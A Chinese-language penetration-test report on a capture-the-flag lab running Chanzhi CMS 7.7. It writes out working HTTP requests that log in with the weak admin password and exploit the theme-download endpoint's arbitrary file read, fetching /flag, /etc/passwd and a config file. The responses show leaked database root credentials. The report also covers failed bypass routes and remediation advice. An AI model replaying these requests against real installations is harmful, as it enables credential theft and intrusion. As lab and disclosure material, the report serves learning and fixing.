# 蝉知 CMS 7.7 靶场渗透测试总报告（node4.anna.nssnode.cn:27835）

- 目标：`http://node4.anna.nssnode.cn:27835/`
- 时间：2026-11-26
- 结论：**已打通**，读取到 `/flag`：`NSSCTF{c102cd2e-1672-4063-b036-9415a3e09328}`
- 利用链：后台弱口令（admin/12345）→ 管理会话 → `ui::downloadtheme` 任意文件读取 → 读取 `/flag`

## 一、测试结论

| 项 | 结果 |
|---|---|
| 是否打通 | 是（读取到 flag，未进一步做命令执行） |
| 入口 | `admin/12345` 弱口令（5 位纯数字），后台 `/admin.php` |
| 核心漏洞 | 后台主题下载接口任意文件读取（`m=ui&f=downloadtheme`） |
| 影响 | 任意文件读取（`/flag`、`/etc/passwd`、`system/config/my.php` 等），泄漏数据库 root 凭据 |
| 前置条件 | 需要一个有效后台管理员会话（本靶场由弱口令满足） |

## 二、目标信息

| 项 | 值 |
|---|---|
| 应用 | 蝉知企业门户 CMS 7.7（页面 `generator=chanzhi7.7`） |
| 中间件 | nginx/1.14.2 |
| 语言 | PHP/5.6.40 |
| 系统 | Alpine Linux（`/etc/passwd` 显示 ash、nginx、mysql 用户） |
| 软 404 | 未知路径回退首页（约 20.7–21.7KB，长度会漂移） |
| 后台入口 | `/admin.php`，登录接口 `POST /admin.php?m=user&f=login` |
| 数据库 | MySQL 127.0.0.1:3306，库 `itislasttime`，用户 `root`，口令 `root`，前缀 `eps_`（来自 `system/config/my.php`） |

## 三、利用链（复现步骤）

### 1. 后台弱口令登录

```http
POST /admin.php?m=user&f=login HTTP/1.1
Host: node4.anna.nssnode.cn:27835
Content-Type: application/x-www-form-urlencoded

account=admin&password=12345&referer=/admin.php
```

响应：

```http
HTTP/1.1 301 Moved Permanently
Location: http://node4.anna.nssnode.cn:27835/admin.php?m=admin&f=index
Set-Cookie: adminsid=6cbv07t58mjd072suc68loi3u6; path=/
```

随后 `GET /admin.php?m=admin&f=index` → `200`（后台首页，约 24KB），会话有效。

### 2. 任意文件读取

`ui::downloadtheme` 接收 `theme` 参数，先 `helper::safe64Decode()` 再直接 `file_get_contents()` 并回显，**没有路径白名单/规范化校验**。safe64 只是 base64 变体（`+`→`-`、`/`→`_`、去 `=`），不构成安全边界。

读取 `/flag`（`/flag` 的 safe64 编码为 `L2ZsYWc`）：

```http
GET /admin.php?m=ui&f=downloadtheme&theme=L2ZsYWc HTTP/1.1
Host: node4.anna.nssnode.cn:27835
Cookie: adminsid=6cbv07t58mjd072suc68loi3u6
```

响应：

```http
HTTP/1.1 200 OK
Content-Disposition: attachment; filename="flag.zip"
Content-Type: application/zip

NSSCTF{c102cd2e-1672-4063-b036-9415a3e09328}
```

（文件名被固定加上 `.zip` 后缀，但内容就是目标文件原文。）

### 3. 扩大证据（同接口）

| 目标文件 | safe64 | 结果 |
|---|---|---|
| `/flag` | `L2ZsYWc` | 200，45 字节 flag |
| `/etc/passwd` | `L2V0Yy9wYXNzd2Q` | 200，1383 字节，暴露 Alpine 用户与 `mysql`/`nginx` 账户 |
| `/var/www/html/system/config/my.php` | `L3Zhci93d3cvaHRtbC9zeXN0ZW0vY29uZmlnL215LnBocA` | 200，319 字节，泄漏 DB `root/root` |

未认证访问该接口时返回 243 字节 JS 跳转（`self.location='/admin.php?m=user&f=login...'`），说明需要后台会话；对本次测试而言弱口令已满足该前提。

## 四、旁路观察（未利用成功，供修复参考）

- 模板编辑 `m=ui&f=editTemplate` 保存时被 `okFile` 校验拦截，要求服务器存在 `/var/www/html/system/tmp/<4字母>.txt` 且内容等于当前会话随机 4 字母（`commonModel::verifyAdmin()`）。该文件无法通过常规上传/重命名写入，故未走“模板注入 PHP → RCE”路线。
- 素材库 `m=file&f=edit` 只改数据库标题，不移动物理文件；文件读取接口 `/file.php` 做了路径限制（`../` 被拒）。
- 微信二维码上传 `m=wechat&f=qrcode&public=1` 的 `account` 可目录穿越（`../dbgyy` → `/data/dbgyy.jpg`），但扩展名固定 `.jpg`，未能写入 `system/tmp/<marker>.txt`。
- MySQL 3306 未对公网开放（`Test-NetConnection` 失败），故未走 `INTO OUTFILE` 路线。

## 五、影响

1. 任意文件读取（以 www-data 权限）：可读源码、配置文件、会话文件、`/flag` 等敏感文件。
2. 配置泄漏：`system/config/my.php` 暴露数据库 root 凭据；若数据库可被其他途径访问，可进一步接管数据。
3. 后台弱口令：`admin/12345` 使攻击者可直接进入后台，叠加任意文件读取，风险为“高”。

## 六、修复建议

1. **修复任意文件读取**：`ui::downloadtheme` 不接受任意路径；应只允许 `system/tmp/` 下由 `exportTheme` 生成的文件（basename + realpath 前缀校验 + 白名单后缀）。
2. **强制强口令**：后台管理员口令至少 8 位、字母数字混合，并限制登录失败次数、加验证码。
3. **收敛敏感接口**：对 `downloadtheme`、`installTheme`、`uploadTheme` 等后台文件接口统一做权限 + 路径校验，服务端日志记录调用者。
4. **最小权限**：Web 进程不应能读 `/flag` 等系统敏感文件（容器内以独立只读挂载/权限隔离）。
5. 移除 `system/config/my.php` 中可被读取的明文 DB root 凭据，改用最小权限数据库账户。

## 七、证据文件

- `_verify27835.txt`：登录、未认证跳转、三次任意文件读取的原始响应摘要。
- 关键响应：`/flag` → `NSSCTF{c102cd2e-1672-4063-b036-9415a3e09328}`
